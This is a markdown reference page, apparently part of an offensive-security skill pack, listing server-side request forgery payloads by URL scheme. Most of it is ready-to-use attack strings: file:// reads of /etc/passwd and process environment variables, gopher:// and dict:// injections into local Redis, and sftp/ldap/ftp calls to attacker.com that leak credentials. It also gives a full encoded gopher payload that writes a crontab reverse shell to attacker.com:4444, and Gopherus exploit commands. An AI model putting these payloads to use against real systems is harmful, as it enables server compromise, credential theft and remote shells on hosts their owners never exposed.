# SSRF — URL Scheme Attacks

> Companion to [SKILL.md](../SKILL.md). Full payload recipes for file/dict/gopher/sftp/ldap/ftp. Gopher TCP injection deep dives (SMTP/MySQL/FastCGI via Gopherus) live in [SCENARIOS.md](../SCENARIOS.md) section 5.

When `http://` is allowed or weakly filtered:

## file:// — local file read
```
file:///etc/passwd
file:///proc/self/environ
file:///proc/net/arp   ← reveals internal network ARP table
file:///proc/net/tcp   ← open network connections
```

## dict:// — Redis / banner tests
```
dict://127.0.0.1:6379/INFO   ← Redis INFO command via dict://
```

## gopher:// — full TCP data injection
```
gopher://127.0.0.1:6379/_INFO%0d%0a   ← Redis via gopher
gopher://127.0.0.1:9200/   ← Elasticsearch
```

## sftp:// / ldap:// / ftp:// — network interaction triggers
```
sftp://attacker.com:11111/   ← triggers SFTP connection (credential hash)
ldap://attacker.com:389/     ← triggers LDAP bind
ftp://attacker.com/          ← triggers FTP connection
```

## Redis Gopher SSRF (full RCE potential)

Writes a crontab reverse shell to `/var/spool/cron/root` via Redis `CONFIG SET dir/dbfilename` + `SAVE`:
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2456%0D%0A%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0A%0A%0A%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

## Gopher tooling (see SCENARIOS.md section 5)

`Gopherus` generates gopher payloads for various services:
```
python3 gopherus.py --exploit mysql
python3 gopherus.py --exploit fastcgi
python3 gopherus.py --exploit redis
```

Also via gopher:
- SMTP — `gopher://127.0.0.1:25/_EHLO%20attacker%0D%0AMAIL%20FROM:...`
- MySQL (no password) — `gopher://127.0.0.1:3306/_[MYSQL_PACKET]`
- FastCGI/PHP-FPM — `gopher://127.0.0.1:9000/_[FASTCGI_PACKET]`
